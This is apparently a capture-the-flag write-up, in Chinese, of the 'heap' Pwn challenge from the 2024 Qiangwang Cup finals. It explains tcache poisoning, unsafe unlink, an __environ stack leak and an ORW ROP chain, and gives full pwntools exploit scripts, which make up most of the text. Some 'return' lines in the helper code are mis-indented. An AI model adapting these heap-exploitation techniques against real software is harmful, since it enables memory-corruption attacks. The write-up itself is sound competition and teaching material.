---
赛事: 强网杯（第八届）
年份: 2024
阶段: 决赛（线下赛，2024-12-06 起，Jeopardy + RealWorld 双赛制）
题目: heap
方向: Pwn
来源: https://xia0ji233.github.io/2024/12/08/qwb2024_final
抓取时间: 2026-12-13
完整度: 完整
---

# heap（Pwn · 强网杯 2024 决赛（线下赛））

## 题面

线下赛 Pwn 题。菜单式堆题，libc 2.31-9.16，依赖 `libcrypto.so.1.1`（AES 加解密输入输出）。
`init_system` 初始化全局 `Key`、`heap_base` 与 seccomp 沙箱（只禁 `execve`）。
增删改查齐备：下标 0–15、固定 0x30 堆块、`safe_malloc` 要求新块与 `Key` 同页、`free` 后存在 UAF。
目标：拿到 shell 读 flag。

## 分析

### 环境准备

libc 为 2.31-9.16，二进制还依赖 `libcrypto.so.1.1`。直接跑会报「libcrypto 用了高版本的 glibc」，
需要把依赖换成本地那份：

```
patchelf --replace-needed libcrypto.so.1.1 ./libcrypto.so.1.1 ./heap
```

（`libcrypto.so.1.1` 自身的依赖也要一并换掉。）

### 程序结构

`init_system` 负责初始化三样东西：全局 `Key`（随机）、`heap_base`、以及 seccomp 沙箱（只禁 `execve`）。

- 增：下标 0–15，固定 **0x30** 堆块；`safe_malloc` 会检查返回地址必须与 `Key` 所在堆块**同页**
  （除最低三位十六进制外完全相同），否则拒绝；
- 删：直接 `free`，**UAF**；
- 改 / 查：输入输出都过 AES 加解密；
- 加密函数：`a2 < 16` 时**不加密**，明文直存。

### 三重限制与对策

| 限制 | 对策 |
| --- | --- |
| 分配地址被钉死在堆首第一页 | 不去分配新指针，直接劫持已有指针 ⇒ **unsafe unlink** |
| 超过 16 字节的输入被随机 `Key` 加密 | tcache bin attack 劫持 `Key` 所在块，2.31 取 free 块会清 `bk`，写 8 字节即可把 `Key` 清零 |
| seccomp 禁 `execve` | 走 **orw**（open / read / write） |

## 利用 / 解题步骤

### 1. 泄 code_base

解密函数把结果输出在栈上，配合一次 add + show 即可：

`add(0, b'a'*0x20); show(0)`，然后 `u64(p.recvuntil(b'\nP')[-8:-2].ljust(8, b'\x00')) - 0x1233`。
（数字输入走 `read`，不必发回车，所以理论上可少覆盖一字节、不用爆破。）

### 2. 把 Key 清零

2.31 的 tcache 有数量检查，必须**先 free 两个块**，再改后进那个块的 `fd`：

```
add(1, b'a'*(0x8+6)); free(0); free(1); edit(1, p8(0xa0)); add(0, b'\x00'*8)
```

重复两遍。这样 `Key` 全零，之后的输入不再被加密。

### 3. 泄 heap_addr

`add(0, b'a'*0x10); free(0); show(0)` 拿到 16 字节，本地 `encrypt(data)` 一次再 `u64(res[8:]) - 0x10`。

### 4. 构造 unsorted bin 泄 libc

```
add(0, decrypt(b'a'*8 + p64(0x431) + p64(0)*4)[:48]); add(14); add(3)
free(14); free(3); edit(3, p64(heap_addr + 0x350))
add(2); add(3); ...循环 add(2)...; free(3); show(0)
libc_addr = u64(res[0x18:0x20]) - 0x215be0 + 0x029000
```

### 5. unsafe unlink

`book = code_base + 0x4080`（BSS 里 `BookList` 指针的地址）。

```
edit(3, decrypt(p64(0) + p64(0x31) + p64(book+0x18-0x18) + p64(book+0x18-0x10) + p64(0)*2))
edit(14, decrypt(p64(0x30) + p64(0xc0)))
free(5)
```

绕检查的推导：glibc 会校验 `p->fd->bk == p && p->bk->fd == p`，取 `x = &p - 0x18`、`y = &p - 0x10`
（`&p` 就是 BSS 里的 `BookList` 指针）即可同时满足两式。
之后 `BookList[3]` 指向自身 `-0x18`，等于拿到任意读写。

### 6. 泄栈 + 栈迁移 ROP

```
edit(3, decrypt(p64(code_base+0x4100) + p64(libc_addr + libc.sym['__environ'])))
edit(0, p32(0x10)*2)
show(1)  →  stack = u64(res[:8]) - 0x138
```

gadgets：`leave = code_base + 0x1AA4`、`pop_rdi = libc + 0x23b6a`、`pop_rsi = libc + 0x2601f`、
`pop_rdx_ret_10 = libc + 0xdfc12`。把 ORW ROP 布置到 `heap_addr + 0x358`，
`open('/flag')` → `read` → `write`。

## exp / 脚本

### 交互封装（encrypt / decrypt / 菜单）

```
from Crypto.Cipher import AES
def encrypt(data):
    key=b'\x00'*16
    cipher = AES.new(key, AES.MODE_ECB)
 return cipher.encrypt(data)
def decrypt(data):
    key=b'\x00'*16
    cipher = AES.new(key, AES.MODE_ECB)
 return cipher.decrypt(data)

def choice(i):
    p.sendafter('>> ',str(i))

def add(idx,content):
    choice(1)
    p.sendlineafter('idx: ',str(idx))
    p.sendafter('content: ',content)
def free(idx):
    choice(2)
    p.sendlineafter('idx: ',str(idx))
def show(idx):
    choice(3)
    p.sendlineafter('idx: ',str(idx))
def edit(idx,content):
    choice(4)
    p.sendlineafter('idx: ',str(idx))
    p.sendafter('content: ',content)
```

### 泄 code_base + 把 Key 清零

```
add(0,b'a'*0x20)
show(0)
code_base=u64(p.recvuntil(b'\nP')[-8:-2].ljust(8,b'\x00'))-0x1233
success('code_base: '+hex(code_base))
add(1,b'a'*(0x8+6))
free(0)
free(1)
edit(1,p8(0xa0))
add(0,b'\x00'*8)
add(0,'\x00'*8)
gdb.attach(p)
```

### 泄 heap_addr

```
add(0,b'a'*0x10)
free(0)
show(0)
show(0)
data=p.recv(16)
res=encrypt(data)
heap_addr=u64(res[8:])-0x10
success('heap_addr: '+hex(heap_addr))
```

### 构造 unsorted bin 泄 libc

```
add(0,decrypt(b'a'*8+p64(0x431)+p64(0)*4)[:48])
add(14,b'a'*8)
add(3,b'a'*8)
free(14)
free(3)
edit(3,p64(heap_addr+0x350))
add(2,b'a'*8)
add(3,b'a'*8)
for i in range(0x10):
    add(2,b'a'*0x8)
free(3)
show(0)
data=p.recv(32)
res=encrypt(data)

libc_addr=u64(res[8*3:8*4])-0x215be0+0x029000
success('libc_addr: '+hex(libc_addr))
```

### glibc unlink_chunk 源码（检查逻辑出处）

```
static void
unlink_chunk (mstate av, mchunkptr p)
{
 if (chunksize (p) != prev_size (next_chunk (p)))
    malloc_printerr ("corrupted size vs. prev_size");

  mchunkptr fd = p->fd;
  mchunkptr bk = p->bk;

 if (__builtin_expect (fd->bk != p || bk->fd != p, 0))
    malloc_printerr ("corrupted double-linked list");

  fd->bk = bk;
  bk->fd = fd;
 if (!in_smallbin_range (chunksize_nomask (p)) && p->fd_nextsize != NULL)
    {
 if (p->fd_nextsize->bk_nextsize != p
	  || p->bk_nextsize->fd_nextsize != p)
	malloc_printerr ("corrupted double-linked list (not small)");

 if (fd->fd_nextsize == NULL)
	{
 if (p->fd_nextsize == p)
	    fd->fd_nextsize = fd->bk_nextsize = fd;
 else
	    {
	      fd->fd_nextsize = p->fd_nextsize;
	      fd->bk_nextsize = p->bk_nextsize;
	      p->fd_nextsize->bk_nextsize = fd;
	      p->bk_nextsize->fd_nextsize = fd;
	    }
	}
 else
	{
	  p->fd_nextsize->bk_nextsize = p->bk_nextsize;
	  p->bk_nextsize->fd_nextsize = p->fd_nextsize;
	}
    }
}
```

### unsafe unlink 的两条核心写操作

```
fd->bk = bk;
bk->fd = fd;
```

### unsafe unlink 布置

```
add(4,b'a'*0x10)
add(5,b'a'*0x10)
add(6,b'a'*0x10)
add(7,b'a'*0x10)
free(6)
free(7)
edit(7,p64(heap_addr+0x10))
add(6,b'a'*8)
add(7,decrypt(b'\xff'*0x20))
book=code_base+0x4080 
edit(3,decrypt(p64(0)+p64(0x31)+p64(book+0x18-0x18)+p64(book+0x18-0x10)+p64(0)*2))
edit(14,decrypt(p64(0x30)+p64(0xc0)))
free(5)
```

### __environ 泄栈 + 栈迁移 ROP

```
edit(3,decrypt(p64(code_base+0x4100)+p64(libc_addr+libc.sym['__environ'])))

edit(0,p32(0x10)*2)

show(1)
res=encrypt(p.recv(16))
print(res.hex())
stack=u64(res[:8])-0x138
success('stack: '+hex(stack))

leave=code_base+0x1AA4
pop_rdi=libc_addr+0x0000000000023b6a
pop_rsi=libc_addr+0x000000000002601f
pop_rdx_ret_10=libc_addr+0x00000000000dfc12
edit(3,p64(heap_addr+0xa0))
edit(0,p64(0))
edit(3,p64(heap_addr+0x10))
edit(0,p64(0))

edit(3,p64(heap_addr+0x4350))
edit(0,b'/flag')
edit(3,p64(heap_addr+0x360))
edit(0,decrypt(p64(pop_rdi)+p64(heap_addr+0x4350)+p64(pop_rsi)+p64(0)+p64(libc_addr+libc.sym['open'])+p64(pop_rdi+1)))
edit(3,p64(heap_addr+0x390))
edit(0,decrypt(p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(heap_addr)+p64(pop_rdx_ret_10)+p64(0x30)))
edit(3,p64(heap_addr+0x3c0))
edit(0,decrypt(p64(libc_addr+libc.sym['read'])+p64(0)*2+p64(pop_rdi+1)))
edit(3,p64(heap_addr+0x3e0))
edit(0,decrypt(p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(heap_addr)+p64(pop_rdx_ret_10)+p64(0x30)))
edit(3,p64(heap_addr+0x3e0+0x30))
edit(0,decrypt(p64(libc_addr+libc.sym['write'])+p64(pop_rdi+1)))

edit(3,p64(stack))
gdb.attach(p,'b *0x555555555aa4')
edit(0,p64(heap_addr+0x358)+p64(leave)[:6])

p.interactive()
```

### 完整 exp

```
from pwn import *
from Crypto.Cipher import AES
def encrypt(data):
    key=b'\x00'*16
    cipher = AES.new(key, AES.MODE_ECB)
 return cipher.encrypt(data)
def decrypt(data):
    key=b'\x00'*16
    cipher = AES.new(key, AES.MODE_ECB)
 return cipher.decrypt(data)

p=process('./heap',aslr=False)

libc=ELF('./libc.so.6')

def choice(i):
    p.sendafter('>> ',str(i))

def add(idx,content):
    choice(1)
    p.sendlineafter('idx: ',str(idx))
    p.sendafter('content: ',content)
def free(idx):
    choice(2)
    p.sendlineafter('idx: ',str(idx))
def show(idx):
    choice(3)
    p.sendlineafter('idx: ',str(idx))
def edit(idx,content):
    choice(4)
    p.sendlineafter('idx: ',str(idx))
    p.sendafter('content: ',content)

add(0,b'a'*0x20)
show(0)
code_base=u64(p.recvuntil(b'\nP')[-8:-2].ljust(8,b'\x00'))-0x1233
success('code_base: '+hex(code_base))
add(1,b'a'*(0x8+6))
free(0)
free(1)
edit(1,p8(0xa0))
add(0,b'\x00'*8)
add(0,'\x00'*8)

add(0,b'a'*0x10)
free(0)
show(0)
show(0)
data=p.recv(16)
res=encrypt(data)
heap_addr=u64(res[8:])-0x10
success('heap_addr: '+hex(heap_addr))

add(0,decrypt(b'a'*8+p64(0x431)+p64(0)*4)[:48])
add(14,b'a'*8)
add(3,b'a'*8)
free(14)
free(3)
edit(3,p64(heap_addr+0x350))
add(2,b'a'*8)
add(3,b'a'*8)
for i in range(0x10):
    add(2,b'a'*0x8)
free(3)
show(0)
data=p.recv(32)
res=encrypt(data)

libc_addr=u64(res[8*3:8*4])-0x215be0+0x029000
success('libc_addr: '+hex(libc_addr))

add(4,b'a'*0x10)
add(5,b'a'*0x10)
add(6,b'a'*0x10)
add(7,b'a'*0x10)
free(6)
free(7)
edit(7,p64(heap_addr+0x10))
add(6,b'a'*8)
add(7,decrypt(b'\xff'*0x20))
book=code_base+0x4080 
edit(3,decrypt(p64(0)+p64(0x31)+p64(book+0x18-0x18)+p64(book+0x18-0x10)+p64(0)*2))
edit(14,decrypt(p64(0x30)+p64(0xc0)))
gdb.attach(p)
free(5)

edit(3,decrypt(p64(code_base+0x4100)+p64(libc_addr+libc.sym['__environ'])))

edit(0,p32(0x10)*2)

show(1)
res=encrypt(p.recv(16))
print(res.hex())
stack=u64(res[:8])-0x138
success('stack: '+hex(stack))

leave=code_base+0x1AA4
pop_rdi=libc_addr+0x0000000000023b6a
pop_rsi=libc_addr+0x000000000002601f
pop_rdx_ret_10=libc_addr+0x00000000000dfc12
edit(3,p64(heap_addr+0xa0))
edit(0,p64(0))
edit(3,p64(heap_addr+0x10))
edit(0,p64(0))

edit(3,p64(heap_addr+0x4350))
edit(0,b'/flag')
edit(3,p64(heap_addr+0x360))
edit(0,decrypt(p64(pop_rdi)+p64(heap_addr+0x4350)+p64(pop_rsi)+p64(0)+p64(libc_addr+libc.sym['open'])+p64(pop_rdi+1)))
edit(3,p64(heap_addr+0x390))
edit(0,decrypt(p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(heap_addr)+p64(pop_rdx_ret_10)+p64(0x30)))
edit(3,p64(heap_addr+0x3c0))
edit(0,decrypt(p64(libc_addr+libc.sym['read'])+p64(0)*2+p64(pop_rdi+1)))
edit(3,p64(heap_addr+0x3e0))
edit(0,decrypt(p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(heap_addr)+p64(pop_rdx_ret_10)+p64(0x30)))
edit(3,p64(heap_addr+0x3e0+0x30))
edit(0,decrypt(p64(libc_addr+libc.sym['write'])+p64(pop_rdi+1)))

edit(3,p64(stack))
gdb.attach(p,'b *0x555555555aa4')
edit(0,p64(heap_addr+0x358)+p64(leave)[:6])

p.interactive()
```

## flag

原帖未贴 flag 明文；利用链完整（作者本人在现场做出）。
